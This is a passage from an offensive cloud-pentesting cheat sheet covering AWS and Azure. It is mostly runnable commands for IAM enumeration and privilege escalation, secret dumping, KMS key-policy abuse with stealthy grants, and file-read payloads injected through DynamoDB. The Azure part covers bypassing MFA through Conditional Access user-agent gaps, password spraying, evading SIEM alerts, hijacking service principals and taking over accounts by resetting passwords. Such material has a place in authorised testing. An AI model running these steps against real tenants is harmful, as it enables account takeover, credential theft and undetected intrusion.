aws iam get-role-policy --role-name <role> --policy-name <name> --profile <profile>
```

### Cross-Account IAM Principal Enumeration (Unauthenticated)

Core mechanism: AWS validates whether a `Principal` ARN referenced in a **resource-based policy** actually exists — at write-time, before any authorization check. This validation happens against a resource **in your own account**, so a candidate ARN pointing at another account leaks its existence via a differential error, with zero API calls ever touching the target account (no CloudTrail footprint there).

> Existence oracle only. Updating your own resource's policy never grants you credentials or access — it only answers "does this ARN exist?". Getting real access to a target role is a separate, independent step (see "Assume the role" below).

#### Prerequisites
- Your own AWS account/credentials with rights to create or edit **one** of: an IAM role's trust policy, an S3 bucket policy, or a Lambda resource policy.
- A candidate wordlist: OSINT/LinkedIn for IAM **users** (often tied to real employees), infra/DevOps naming conventions for IAM **roles** (`admin`, `readonly`, `deploy`, `backup`, `<product>-role` — roles are never named after people).

#### Vector 1 — IAM Role Trust Policy
```bash
# policy.json — Deny statement is enough, we only care about the API response
cat > policy.json << 'EOF'
{
    "Version": "2012-10-17",
    "Statement": [
        {
            "Sid": "EnumRoles",
            "Effect": "Deny",
            "Action": "sts:AssumeRole",
            "Principal": {
                "AWS": "arn:aws:iam::<target-account-id>:user/<candidate>"
            }
        }
    ]
}
EOF

aws iam update-assume-role-policy --role-name <your-own-role> --policy-document file://policy.json --profile <profile>
# MalformedPolicyDocument / "Invalid principal in policy" → candidate does NOT exist
# Success (no error)                                      → candidate EXISTS
```
> `--role-name` must be a role that already exists in **your own account** and that your identity has `iam:UpdateAssumeRolePolicy` rights on. If your identity's permission is resource-scoped to one specific role name, that name won't be discoverable via self-enum (`list-roles`, `list-user-policies` etc. will all be denied) — check the engagement's provided materials/hints for it instead of brute-forcing blind.

#### Vector 2 — S3 Bucket Policy
```bash
cat > s3_policy.json << 'EOF'
{
    "Version": "2012-10-17",
    "Statement": [
        {
            "Sid": "IAM Enum",
            "Effect": "Deny",
            "Principal": { "AWS": "arn:aws:iam::<target-account-id>:role/<candidate>" },
            "Action": "s3:GetObject",
            "Resource": "arn:aws:s3:::<your-own-bucket>/*"
        }
    ]
}
EOF

aws s3api put-bucket-policy --bucket <your-own-bucket> --policy file://s3_policy.json --profile <profile>
# Same differential: malformed principal error vs silent success
```

#### Vector 3 — Lambda Function Resource Policy
```bash
aws lambda add-permission \
  --function-name <your-own-function> \
  --action lambda:GetFunction \
  --statement-id IAMEnum \
  --principal "arn:aws:iam::<target-account-id>:role/<candidate>" \
  --profile <profile>
```

#### Vector 4 — AWS Console Login Screen (users only)
Console → Sign in → "Root user" → enter a candidate email. A valid AWS-registered email prompts for a password; note the false-positive case where the email has an Amazon (not AWS) account — subtly different form layout, no password-required distinction otherwise.

#### Automate with pacu
```bash
pacu
import_keys <profile>

run iam__enum_users --role-name <your-own-role> --account-id <target-account-id> --word-list <wordlist>
run iam__enum_roles --role-name <your-own-role> --account-id <target-account-id> --word-list <wordlist>
```
> `iam__enum_roles` additionally tries `sts:AssumeRole` on every confirmed role — this is the one place where pure enumeration can turn into a real foothold, if the target role's own trust policy is misconfigured (see below).

#### Assume the role (separate step, separate trust policy)
Only applies to **roles** (never users). Success depends entirely on the target role's own trust policy — unrelated to whatever you did in Vector 1-3 above.
```bash
aws sts assume-role --role-arn arn:aws:iam::<target-account-id>:role/<role> --role-session-name pentest --profile <profile>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<SessionToken>
aws sts get-caller-identity
```
> If the role's attached policy is scoped to one resource (not full admin despite the name), a blanket `aws s3 ls` will fail on `s3:ListAllMyBuckets` — check `aws iam get-role --role-name <role>` (often leaks the target resource in `Description`) and `list-attached-role-policies` / `list-role-policies` for the actual scoped ARN, then hit that resource directly.

#### Trust policy misconfiguration — `aws:username` condition
```json
"Principal": { "AWS": "*" },
"Condition": { "StringEquals": { "aws:username": "<name>" } }
```
`aws:username` is a bare string, not scoped to any account. `Principal: "*"` + this condition lets **any external AWS account** satisfy it just by naming one of their own IAM users identically — a classic trust-policy anti-pattern. Fix: scope with an explicit `Principal` ARN or `aws:PrincipalAccount` condition instead.

### Hidden data locations
IAM metadata fields are rarely audited — check all of these:

| Field | Command |
|---|---|
| Policy `Description` | `aws iam get-policy --policy-arn <arn>` |
| Policy `Resource` field | `aws iam get-policy-version --policy-arn <arn> --version-id <v>` |
| Inline policy `Sid` | `aws iam get-user-policy --user-name <u> --policy-name <p>` |
| Group `Path` | `aws iam list-groups-for-user --user-name <u>` |
| Role `Tags` | `aws iam list-role-tags --role-name <r>` |
| User `Tags` | `aws iam list-user-tags --user-name <u>` |

### Privilege Escalation — quick reference

| Permission | Path |
|---|---|
| `iam:AttachUserPolicy` | Attach `AdministratorAccess` to yourself |
| `iam:CreatePolicyVersion` | Create new policy version with `Action: *` |
| `iam:SetDefaultPolicyVersion` | Roll back to old version with broader permissions |
| `iam:CreateAccessKey` | Create keys for another user |
| `iam:UpdateLoginProfile` | Set console password for another user |
| `iam:TagUser` + `iam:CreateAccessKey` (tag-conditioned) | Tag target to satisfy condition, then create keys |
| `iam:PassRole` + `lambda:CreateFunction` + `lambda:InvokeFunction` | Create Lambda with admin role, invoke to execute as that role |
| `iam:PassRole` + `ec2:RunInstances` | Launch EC2 with admin role, read IMDS credentials |
| `ssm:StartSession` + EC2 w/ SSM agent | Shell on EC2 without SSH |

### Privesc — Policy Version Rollback
Managed policies store up to 5 versions. Old versions are never auto-deleted.

```bash
# Read all versions
for v in v1 v2 v3 v4 v5; do
  echo "=== $v ==="
  aws iam get-policy-version --policy-arn <arn> --version-id $v --profile <profile> 2>/dev/null
done

# Set old version as default
aws iam set-default-policy-version --policy-arn <arn> --version-id <v> --profile <profile>
```
> Look for versions with `"Action": "*"`. Changing the default only updates a pointer — minimal API footprint.

### Privesc — Tag + CreateAccessKey
When `iam:CreateAccessKey` has a tag condition and you have `iam:TagUser`:

```bash
aws iam tag-user --user-name <target> --tags Key=<key>,Value=<value> --profile <profile>
aws iam list-user-tags --user-name <target> --profile <profile>
aws iam list-access-keys --user-name <target> --profile <profile>
# If 2 keys exist — delete inactive one first
aws iam delete-access-key --user-name <target> --access-key-id <id> --profile <profile>
aws iam create-access-key --user-name <target> --profile <profile>
```

### Privesc — MFA-Required Role
When Trust Policy has `aws:MultiFactorAuthPresent: true`:

```bash
# Create virtual MFA device
aws iam create-virtual-mfa-device \
  --virtual-mfa-device-name <name> \
  --outfile /tmp/qr.png \
  --bootstrap-method QRCodePNG \
  --profile <profile>

xdg-open /tmp/qr.png  # scan with authenticator app

# Enable MFA (two consecutive TOTP codes required)
aws iam enable-mfa-device \
  --user-name <user> \
  --serial-number arn:aws:iam::<account>:mfa/<name> \
  --authentication-code1 <code1> \
  --authentication-code2 <code2> \
  --profile <profile>

# Get MFA-authenticated session token
aws sts get-session-token \
  --serial-number arn:aws:iam::<account>:mfa/<name> \
  --token-code <code> \
  --profile <profile>

export AWS_ACCESS_KEY_ID=<key>
export AWS_SECRET_ACCESS_KEY=<secret>
export AWS_SESSION_TOKEN=<token>

# Now assume the MFA-protected role
aws sts assume-role --role-arn <arn> --role-session-name pentest
```

---

## Secrets Manager

First thing to dump after getting elevated creds. DB passwords, API keys, tokens — all here. Try multiple regions.

```bash
aws secretsmanager list-secrets --region us-east-1 --profile <profile>
aws secretsmanager get-secret-value --secret-id <name-or-arn> --region <region> --profile <profile>
```
> `list-secrets` is just metadata — always follow with `get-secret-value` to get the actual value.

---

## STS — Temporary Credentials

```bash
# Assume role
aws sts assume-role \
  --role-arn arn:aws:iam::<account>:role/<role> \
  --role-session-name pentest \
  --profile <profile>

# Verify identity after assuming
aws sts get-caller-identity
```
> Always re-run `get-caller-identity` after assuming to confirm the switch worked.

---

## DynamoDB

NoSQL key-value database. Check if app reads from DynamoDB and passes data into system commands or renderers without sanitization.

```bash
# List tables
aws dynamodb list-tables --region us-east-1 --profile <profile>

# Dump all records from table
aws dynamodb scan --table-name <table> --region us-east-1 --profile <profile>

# Create table
aws dynamodb create-table \
  --table-name <table> \
  --attribute-definitions AttributeName=<key>,AttributeType=S \
  --key-schema AttributeName=<key>,KeyType=HASH \
  --provisioned-throughput ReadCapacityUnits=10,WriteCapacityUnits=10 \
  --region us-east-1 --profile <profile>

# Write item — inject malicious payload
aws dynamodb put-item \
  --table-name <table> \
  --item '{"<key>":{"S":"<value>"},"data":{"S":"<payload>"}}' \
  --region us-east-1 --profile <profile>
```

> If a service reads `data` from DynamoDB and passes it to a PDF renderer (wkhtmltopdf, pd4ml) — inject `<iframe src="file:///etc/passwd">` or `<iframe src="file:///root/.aws/credentials">`.

---

## KMS

**Key Management Service** — AWS's managed key store. KMS generates and holds the key material (CMK / "KMS key") inside the service; the raw key **never leaves AWS and can never be exported**. You don't get a key — you send KMS a ciphertext and it hands back plaintext *if your IAM identity is allowed to*. That's the whole point for us: **`kms:Decrypt` on a key is equivalent to owning every secret that key protects**, without ever touching the key itself.

**Why it exists in a target environment** — everything "encrypted at rest" in AWS is envelope encryption backed by KMS:

| Consumer | What KMS protects |
|---|---|
| SSM Parameter Store | `SecureString` values (`--with-decryption` → `kms:Decrypt`) |
| Secrets Manager | secret payloads (`KmsKeyId` field; empty = default AWS-managed key) |
| S3 (SSE-KMS) | object bodies — `GetObject` also needs `kms:Decrypt` |
| EBS / RDS / DynamoDB | volume & DB encryption |
| Direct API | app-level blobs — config files, credential dumps, `*.enc` files dropped on a host |

So a lone encrypted file found on a box (`servers.enc`, `backup.enc`, `config.enc`) is usually **not** crackable offline — it's a KMS ciphertext blob. The blob is useless without the key, but the key is useless to the owner without IAM, so the attack is always "find creds that can call `kms:Decrypt`", never "crack the file".

### Enumerate keys
```bash
# keep the repeated flags in one variable — LocalStack/CTF setups need --endpoint-url
E="--region us-east-1 --profile <profile>"
# LocalStack: E="--region us-east-1 --profile <profile> --endpoint-url http://localhost:4566"

aws kms list-keys $E
aws kms list-aliases $E          # alias names leak purpose: alias/prod-db, alias/backups

# what each key actually is — state, usage, and algorithm family
for k in $(aws kms list-keys --query 'Keys[].KeyId' --output text $E); do
  aws kms describe-key --key-id "$k" \
    --query 'KeyMetadata.[KeyId,KeyState,KeyUsage,CustomerMasterKeySpec]' \
    --output text $E
done

# who is allowed to use it — key policy is SEPARATE from IAM policy
aws kms get-key-policy --key-id <key-id> --policy-name default --output text $E
aws kms list-grants --key-id <key-id> $E
```
> Read `describe-key` output before trying anything: `KeyState` must be `Enabled` (`PendingDeletion`/`Disabled` won't decrypt), and `KeyUsage: SIGN_VERIFY` keys **cannot** decrypt at all — only `ENCRYPT_DECRYPT` can.
> `CustomerMasterKeySpec` decides the syntax: `SYMMETRIC_DEFAULT` needs no algorithm flag; `RSA_2048` / `RSA_4096` **require** `--encryption-algorithm`.

### Decrypt data
```bash
# symmetric key — no --encryption-algorithm, no --key-id needed (key ID is embedded in the blob)
aws kms decrypt --ciphertext-blob fileb://secret.enc \
  --output text --query Plaintext $E | base64 -d

# asymmetric (RSA) key — both --key-id and --encryption-algorithm are mandatory
aws kms decrypt --ciphertext-blob fileb://servers.enc \
  --key-id <key-id> \
  --encryption-algorithm RSAES_OAEP_SHA_256 \
  --output text --query Plaintext $E | base64 -d
```
> `Plaintext` comes back **base64** — always `| base64 -d`. If the decoded result is still binary garbage starting with `1f 8b 08`, it's gzip: pipe it into `gunzip`.

```bash
# plaintext was compressed before encryption — decrypt, decode, decompress
aws kms decrypt --ciphertext-blob fileb://servers.enc \
  --key-id <key-id> --encryption-algorithm RSAES_OAEP_SHA_256 \
  --output text --query Plaintext $E | base64 -d > out.gz
file out.gz            # "gzip compressed data" confirms it
gunzip -c out.gz 2>/dev/null
```
> `gunzip: trailing garbage ignored` is **not** an error — that's RSA null-padding after the gzip stream. If it printed the content, you're done; the two-step version above just silences the warning.
> No `--key-id` given on an RSA key → `IncorrectKeyException`. Wrong `--encryption-algorithm` → `InvalidCiphertextException`. Neither means the blob is bad — loop over every `Enabled` / `ENCRYPT_DECRYPT` key from `describe-key` and retry.

### Key Policy Abuse
Unlike the rest of AWS, a KMS key has its **own resource policy** that is evaluated *in addition* to IAM — a key policy can grant a principal decrypt rights even when IAM says nothing, including **cross-account**. Always read `get-key-policy` before concluding you have no access.

```bash
# grant yourself use of the key (needs kms:PutKeyPolicy — usually admin-level)
aws kms put-key-policy --key-id <key-id> --policy-name default --policy file://policy.json $E

# quieter alternative — a grant is an additive permission, no existing policy is overwritten
aws kms create-grant --key-id <key-id> \
  --grantee-principal arn:aws:iam::<account>:user/<you> \
  --operations Decrypt $E
```
> `create-grant` is the stealthier of the two: `put-key-policy` **replaces** the whole policy (easy to lock out the real admins and get noticed), a grant just appends.
> Never touch `schedule-key-deletion` / `disable-key` — destroying a CMK destroys every secret, snapshot and backup under it irreversibly. Out of scope on any engagement.

---

## IAM Role Chaining

When a role has `sts:AssumeRole` on another role — chain assumptions to escalate privileges.

### Detect
```bash
aws iam list-attached-role-policies --role-name <role> --profile <profile>
aws iam get-policy-version --policy-arn <arn> --version-id <v> --profile <profile>
# Look for: "Action": "sts:AssumeRole", "Resource": "arn:aws:iam::<account>:role/<target>"
```

### Assume the next role
```bash
aws sts assume-role \
  --role-arn <target-role-arn> \
  --role-session-name pentest \
  --profile <current-profile>

export AWS_ACCESS_KEY_ID=<key>
export AWS_SECRET_ACCESS_KEY=<secret>
export AWS_SESSION_TOKEN=<token>
aws sts get-caller-identity
```

> Pattern: RoleA (IRSA) → `sts:AssumeRole` → RoleB (elevated) → DynamoDB/S3/Secrets Manager

---

# Azure

## AWS → Azure Mapping

| AWS | Azure |
|-----|-------|
| IAM Users / Roles | Azure AD (Entra ID) Users / Service Principals |
| IAM Policies | RBAC Role Assignments |
| EC2 | Virtual Machine / App Service |
| S3 | Blob Storage |
| Secrets Manager | Key Vault |
| SSM Parameter Store | App Configuration / Key Vault |
| VPC | VNet + NSG |
| Instance Metadata (169.254.169.254) | Instance Metadata (169.254.169.254) — same IP, different API |
| STS AssumeRole | Managed Identity token request |
| CloudTrail | Azure Monitor / Activity Log |
| IAM Role on EC2 | Managed Identity on VM/App Service |
| Lambda | Azure Function App |
| Organizations | Management Groups |

---

## CLI vs PowerShell — Quick Reference

CLI and PowerShell don't always give the same results. PowerShell often shows more details or gives access to things CLI just doesn't expose.

| What                 | CLI (bash)                             | PowerShell                                     |
| -------------------- | -------------------------------------- | ---------------------------------------------- |
| Login                | `az login`                             | `Connect-AzAccount`                            |
| List resources       | `az resource list`                     | `Get-AzResource`                               |
| Role assignments     | `az role assignment list`              | `Get-AzRoleAssignment`                         |
| List users           | `az ad user list`                      | `Get-AzADUser`                                 |
| List groups          | `az ad group list`                     | `Get-AzADGroup`                                |
| Group members        | `az ad group member list --group <id>` | `Get-AzADGroupMember -GroupObjectId <id>`      |
| Add to group         | no native way                          | `Add-AzADGroupMember`                          |
| List SPs             | `az ad sp list --all`                  | `Get-AzADServicePrincipal`                     |
| List App Regs        | `az ad app list --all`                 | `Get-AzADApplication`                          |
| App owners           | painful                                | `Get-AzADApplicationOwner -ApplicationId <id>` |
| Add secret to SP     | `az ad app credential reset`           | `New-AzADAppCredential`                        |
| Key Vault secrets    | `az keyvault secret list`              | `Get-AzKeyVaultSecret`                         |
| Storage containers   | `az storage container list`            | `Get-AzStorageContainer`                       |
| Automation runbooks  | `az automation runbook list`           | `Get-AzAutomationRunbook`                      |
| Automation variables | limited                                | `Get-AzAutomationVariable`                     |
| VM run command       | `az vm run-command invoke`             | `Invoke-AzVMRunCommand`                        |

> **Rule:** if CLI gives `Forbidden` or returns nothing useful — switch to PowerShell. Especially for group membership, App Registration owners, and Automation Account stuff.

---

## Credentials & Setup

### Login
```bash
az login                          # browser-based
az login --use-device-code        # device code flow (headless)
az login -u <user> -p '<pass>'    # username/password (ROPC)
az login -u <user> -p '<pass>' --allow-no-subscriptions  # for accounts with no subscription
```

```powershell
Connect-AzAccount                              # browser-based
Connect-AzAccount -UseDeviceAuthentication     # device code
Connect-AzAccount -Credential (Get-Credential) # username/password
```

> If the password has `!!` in it — bash history expansion will break it. Use `set +H` before the command or wrap in single quotes.

### Get Graph API token via ROPC (when az cli session won't switch accounts)
```bash
set +H
curl -s -X POST "https://login.microsoftonline.com/<tenantId>/oauth2/v2.0/token" \
  -d "grant_type=password&client_id=1950a258-227b-4e31-a9cf-717495945fc2&username=<user>&password=<pass>&scope=https://graph.microsoft.com/.default"

# Extract token directly
TOKEN=$(curl -s -X POST "https://login.microsoftonline.com/<tenantId>/oauth2/v2.0/token" \
  -d "grant_type=password&client_id=1950a258-227b-4e31-a9cf-717495945fc2&username=<user>&password=<pass>&scope=https://graph.microsoft.com/.default" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")
```
> `client_id=1950a258-227b-4e31-a9cf-717495945fc2` — public Microsoft Azure PowerShell app ID. Use it for ROPC without registering your own app.

### Check token scopes (what the account can do)
```bash
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep -E "scp|roles|wids"
```
- `scp` — delegated permissions
- `wids` — directory role IDs (Global Admin = 62e90394-69f5-4237-9190-012177145e10)
- `roles` — application permissions

### Configure & switch accounts
```bash
az account list --all
az account set --subscription <id>
az account show
```

```powershell
Get-AzContext
Set-AzContext -Subscription <id>
Get-AzSubscription
```

### Credential precedence
1. Environment variables (`AZURE_CLIENT_ID`, `AZURE_CLIENT_SECRET`, `AZURE_TENANT_ID`)
2. `az login` / `Connect-AzAccount` session (`~/.azure/`)
3. Managed Identity (inside Azure VM/App Service)

---

## Conditional Access / MFA Bypass

Conditional Access policies apply their MFA/device/location requirements based on matching conditions (target resource, client app ID, user agent, location, device platform). Coverage is opt-in per condition, not default-deny — a policy can list every device platform it "knows about" (Windows, macOS, iOS, Android, Linux) and still have a gap, because the evaluation is a simple string match against the request's user agent. A user agent that doesn't match **any** listed platform (e.g. a games console, an obscure client) satisfies none of the conditions the policy is keying on — access granted, MFA never triggered.

Root cause is the underlying **ROPC (Resource Owner Password Credentials)** flow: username+password go straight to the token endpoint in one request, no interactive challenge — Microsoft's own docs say ROPC is incompatible with MFA. Any tool driving ROPC (not just FindMeAccess) hits the same gap if the tenant's Conditional Access has one.

```bash
git clone https://github.com/absolomb/FindMeAccess
cd FindMeAccess && pip install -r requirements.txt

# audit only — no token, just tells you if a request would trigger MFA per resource/client combo
python3 findmeaccess.py audit -u <user@tenant.com> -p '<password>'

# get a token for a specific resource + client, default user agent (Windows 10 Chrome) — likely MFA-blocked
python3 findmeaccess.py token -u <user@tenant.com> -p '<password>' \
  -r "https://management.azure.com" \
  -c "d3590ed6-52b3-4102-aeff-aad2292ab01c"   # Microsoft Azure PowerShell client ID

# same request, uncommon user agent — tests whether CA's device-platform match has a gap
python3 findmeaccess.py token -u <user@tenant.com> -p '<password>' \
  -r "https://management.azure.com" \
  -c "d3590ed6-52b3-4102-aeff-aad2292ab01c" \
  --user_agent "Mozilla/5.0 (PlayStation 5 3.03/SmartTV) AppleWebKit/605.1.15 (KHTML, like Gecko)"
```

> `set +H` first if the password contains `!` — bash history expansion mangles it otherwise.
> Try several `-r` (resource) / `-c` (client ID) combos — a gap on one resource/client pair doesn't mean every pair is open; each is evaluated against CA independently.

### Use the bypassed token directly with RBAC — skip Azure CLI entirely

Azure CLI (`az login`) doesn't accept a raw access token as a login method — but PowerShell's Az module does. This lets you take a token obtained by any means (FindMeAccess, ROPC curl, a leaked token) straight into a working session without ever re-authenticating through a path that would hit Conditional Access again.

```powershell
$token = "<access_token from FindMeAccess or ROPC>"
Connect-AzAccount -AccessToken $token -AccountId "<any-arbitrary-string>"   # AccountId isn't validated — just a local session label

Get-AzContext              # confirm identity
Get-AzResource              # RBAC-visible resources for this identity — straight to enumeration, no portal, no interactive MFA prompt
Get-AzRoleAssignment
```

> One token = one resource audience (`aud` claim, e.g. `management.azure.com`). Need Graph too? Get a **second** token from FindMeAccess/ROPC with `-r "https://graph.microsoft.com"` — tokens aren't interchangeable across audiences (same rule as the Managed Identity token audience limitation below).

---

## Enumeration

```bash
az account show
az ad signed-in-user show
az account list --all
az resource list --output table
```

```powershell
Get-AzContext
Get-AzResource | Format-Table Name, ResourceType, ResourceGroupName
Get-AzRoleAssignment  # all assignments for current user + inherited through groups
```

---

## SIEM Evasion — Low-Noise Enumeration

### Low-noise (safe to run freely)
```
az webapp show / identity show / auth show
az role assignment list
az resource list
az ad user list / group list
az keyvault list
az storage account list
GET requests to Graph API
GET requests to management.azure.com
```

### High-noise (triggers SIEM — use carefully)
```
az webapp config appsettings list   ← secrets access, often alerted
az webapp config appsettings set    ← config change
az webapp restart                   ← service disruption
az role assignment create/delete    ← privilege change
az keyvault secret set/delete       ← secret modification
Any POST/PATCH/DELETE to Graph API  ← write operations
Password resets                     ← always alerted
New service principal creation      ← always alerted
```

> Rule: GET = read = low noise. POST/PATCH/PUT/DELETE = write = high noise.

---

## Azure AD (Entra ID)

### Users
```bash
az ad user list --output table
az ad user show --id <upn-or-objectid>
```

```powershell
Get-AzADUser | Select-Object DisplayName, UserPrincipalName, Id | Format-Table
Get-AzADUser -UserPrincipalName <upn>

# dump all users to file
Get-AzADUser | Select-Object DisplayName, UserPrincipalName | Export-Csv /tmp/users.csv
```

### Groups
```bash
az ad group list --output table
az ad group member list --group <name-or-id>
az ad group show --group <name-or-id>
```

```powershell
Get-AzADGroup | Format-Table DisplayName, Id, Description
Get-AzADGroupMember -GroupObjectId <id>

# add yourself to group (if you're owner)
Add-AzADGroupMember -TargetGroupObjectId <group-id> -MemberObjectId <your-id>
```

### Service Principals
```bash
az ad sp list --all --output table
az ad sp show --id <appId-or-objectid>
```

```powershell
Get-AzADServicePrincipal | Format-Table DisplayName, AppId, Id
Get-AzADServicePrincipal -DisplayName <name>
```

### App Registrations
```bash
az ad app list --all --output table
az ad app show --id <appId>
```

```powershell
Get-AzADApplication | Format-Table DisplayName, AppId, Id

# find apps where you're owner
Get-AzADApplication | ForEach-Object {
    $owners = Get-AzADApplicationOwner -ApplicationId $_.Id
    if ($owners.UserPrincipalName -contains "<your-upn>") {
        $_ | Select-Object DisplayName, AppId, Id
    }
}

# owners of a specific app
Get-AzADApplicationOwner -ApplicationId <app-id>
```

### Username Enumeration / Password Spray (pre-auth, no creds needed)

Generate email permutations from a known first/last name (needed since you rarely know the company's exact naming convention up front):

```bash
git clone https://github.com/urbanadventurer/username-anarchy
cd username-anarchy
ruby username-anarchy --suffix @<domain> <FirstName> <LastName> > emails.txt
```

Validate which permutation is a real Entra ID account + spray a password, in one pass — uses Microsoft's enum-friendly endpoint (not the normal login flow, so no lockout/MFA prompt noise):

```bash
git clone https://github.com/gremwell/o365enum
cd o365enum
cp ../username-anarchy/emails.txt .
python3 o365enum.py -u emails.txt -p '<password>' -n 1 -m office.com
```

> `-n 1` = 1 request/sec (throttle to avoid tripping Smart Lockout / Entra ID Protection alerts). Output `1` next to an email = valid account AND correct password.

PowerShell equivalent via **AADInternals** (`Install-Module AADInternals`):

```powershell
Get-Content ./emails.txt | Invoke-AADIntUserEnumerationAsOutsider -Method Normal
```

> Same enum-endpoint trick as o365enum, just wrapped as a native pwsh cmdlet — no separate Python tool needed if you're already in a pwsh session (e.g. from a compromised host or Cloud Shell).

> Once you have valid creds, plain `az login -u <upn> -p '<pass>'` may still succeed even with MFA nominally enforced — worth trying directly, since misconfigured Conditional Access / a compromised external auth provider can silently satisfy the MFA claim (see [Conditional Access / MFA Bypass](#conditional-access--mfa-bypass)).

### ROADrecon

Best tool for a full Entra ID dump into a local DB with a web UI you can actually navigate.

```bash
# auth via existing az cli token (preferred — avoids Microsoft blocking the request)
AADGraph=$(az account get-access-token --resource https://graph.windows.net/ --query accessToken --output tsv)
roadrecon auth --access-token $AADGraph

# or directly with username/password (Microsoft sometimes blocks this)
roadrecon auth -u <user> -p <pass>

# collect everything
roadrecon gather

# start web UI → http://127.0.0.1:5000
roadrecon gui

# export to BloodHound
roadrecon plugin bloodhound --neodatabase localhost -du neo4j -dp password
```

> Collects: users, groups, applications, service principals, role assignments, conditional access policies, devices.
> In the web UI: Users → your user → "Owned objects" tab — shows everything you control.

---

## RBAC

Controls what Azure resources an identity can access. Roles are assigned at scope: Management Group > Subscription > Resource Group > Resource.

### Key built-in roles
| Role | Access |
|------|--------|
| Owner | Full access + manage permissions |
| Contributor | Full access, cannot manage permissions |
| Reader | Read-only |
| User Access Administrator | Manage permissions only |
| Key Vault Secrets User | Read secret values |
| Key Vault Reader | Read metadata, not values |
| Storage Blob Data Reader | Read blobs |
| Storage Blob Data Contributor | Read/write/delete blobs |
| Website Contributor | Manage App Service (includes Kudu access) |

### Enumeration
```bash
az role assignment list --assignee <upn-or-objectid> --output table
az role assignment list --all --output table
az role definition list --output table

# check what a custom role actually allows
az role definition list --query "[?roleName=='<custom role name>']" -o json
```

```powershell
Get-AzRoleAssignment  # current user + inherited through groups
Get-AzRoleAssignment -ObjectId <objectid>
Get-AzRoleAssignment -Scope /subscriptions/<subId>/resourceGroups/<rg>
```

---

## Service Principal Abuse

The main lateral movement path in Azure. If you own the App Registration or have AZAppAdmin — just add your own secret and login as the SP. The SP usually has way more permissions than the user you started with.

```
Your user → AZOwner/AZAppAdmin → App Registration → Add credential → Login as SP → SP permissions
```

### Add Secret to SP (AZOwner/AZAppAdmin)

```bash
# CLI
az ad app credential reset --id <app-id> --append
# --append = keeps existing secrets, just adds yours on top

# or capture output directly
az ad app credential reset --id <app-id> --append \
  | python3 -c "import sys,json; d=json.load(sys.stdin); print(d['appId'], d['password'], d['tenant'])"
```

```powershell
# PowerShell
$cred = New-AzADAppCredential -ApplicationId <app-id> -EndDate (Get-Date).AddYears(1)
$cred.SecretText  # your new secret
```

### Login as Service Principal

```bash
az login --service-principal \
  -u <appId> \
  -p '<secret>' \
  --tenant <tenantId>

az account show  # verify
az resource list --output table  # see what the SP can access
```

```powershell
$sp = New-Object PSCredential("<appId>", (ConvertTo-SecureString "<secret>" -AsPlainText -Force))
Connect-AzAccount -ServicePrincipal -Credential $sp -Tenant <tenantId>

Get-AzContext
Get-AzResource
Get-AzRoleAssignment
```

> After logging in as SP — run `Get-AzRoleAssignment` and `Get-AzResource` to see what it has access to.

---

## Authentication Administrator Abuse

Can reset passwords and MFA for non-privileged users. Great for taking over regular accounts that might have interesting resource access.

```
Your user → Authentication Administrator role → reset password of target user → login as them
```

```powershell
# find non-admin users (potential targets)
Get-AzADUser | Where-Object { $_.UserPrincipalName -notlike "*admin*" }

# reset password via Graph API
$body = @{ passwordProfile = @{ password = "NewP@ss2024!"; forceChangePasswordNextSignIn = $false } } | ConvertTo-Json
$headers = @{ Authorization = "Bearer $TOKEN"; "Content-Type" = "application/json" }
Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/users/<objectId>" -Method PATCH -Headers $headers -Body $body

# or via az cli
az ad user update --id <upn> --password "NewP@ss2024!" --force-change-password-next-sign-in false
```

> **Limitation:** Authentication Administrator can't reset passwords for Global Admin, Privileged Role Admin, or another Authentication Administrator.

---

## Azure Blob Storage

Equivalent to S3. Containers have three access levels:
- **Private** — requires authentication and explicit role (Storage Blob Data Reader minimum)
- **Blob** — anonymous read access to individual blobs (no container listing)
- **Container** — full anonymous read including container listing

### Attack vectors
1. **Anonymous public container** — no auth required
2. **Credentials in blobs** — config files, XML, JSON with hardcoded secrets
3. **Overprivileged user** — Storage Blob Data Reader can download everything
4. **SAS token leak** — Shared Access Signature in URL gives time-limited access without login
5. **Storage Account Key** — full access, bypasses RBAC completely

### Enumeration flow
```bash
# Find storage accounts
az storage account list --output table

# Anonymous access check (no auth)
curl "https://<account>.blob.core.windows.net/<container>?restype=container&comp=list"

# List containers (authenticated via RBAC)
az storage container list --account-name <account> --auth-mode login --output table

# List blobs
az storage blob list --account-name <account> --container-name <container> --auth-mode login --output table

# Download
az storage blob download --account-name <account> --container-name <container> \
  --name <file> --auth-mode login --file /tmp/<file>
```

```powershell
$sa = Get-AzStorageAccount -ResourceGroupName <rg> -Name <account>
$ctx = $sa.Context
Get-AzStorageContainer -Context $ctx
Get-AzStorageBlob -Container <container> -Context $ctx
Get-AzStorageBlobContent -Container <container> -Blob <file> -Destination /tmp/ -Context $ctx
```

### Storage Account Key-based access

If `az storage container list --auth-mode login` → Forbidden — try with a key instead.

```bash
# get keys (requires listKeys action)
az storage account keys list --account-name <account> --resource-group <rg>

# use key to access
az storage container list --account-name <account> --account-key <key>
az storage blob list --account-name <account> --container-name <container> --account-key <key>
az storage blob download --account-name <account> --container-name <container> \
  --name <file> --account-key <key> --file /tmp/<file>
```

```powershell
$keys = Get-AzStorageAccountKey -ResourceGroupName <rg> -Name <account>
$ctx = New-AzStorageContext -StorageAccountName <account> -StorageAccountKey $keys[0].Value
Get-AzStorageContainer -Context $ctx
Get-AzStorageBlob -Container <container> -Context $ctx
```

> Storage Account Key = root access to everything in that storage account. RBAC doesn't matter at all.

### Data-plane token limitation — Storage

`Get-AzStorageContainer`/`Get-AzStorageBlob*` need a token scoped for `storage.azure.com`, but a session started via `Connect-AzAccount -AccessToken` only holds the one ARM-scoped token you gave it and can't silently mint a new one — fails with `[AccessTokenAuthenticator] failed to retrieve access token for resource 'StorageOAuthEndpointResourceId'`. Fix: get a **second** token (same MSI/IMDS endpoint, just change `resource=`), skip Az cmdlets, hit the Storage REST API directly with a bare `Authorization: Bearer` header — no session/login needed for a single HTTP call.

```bash
# get a Storage-scoped token from the same MSI endpoint used above
curl -s "$MSI_ENDPOINT?resource=https://storage.azure.com&api-version=2019-08-01&client_id=<guid>" \
  -H "X-IDENTITY-HEADER: $MSI_SECRET"
```

```bash
TOKEN_STORAGE="<access_token>"

# list containers in the account (path = account root)
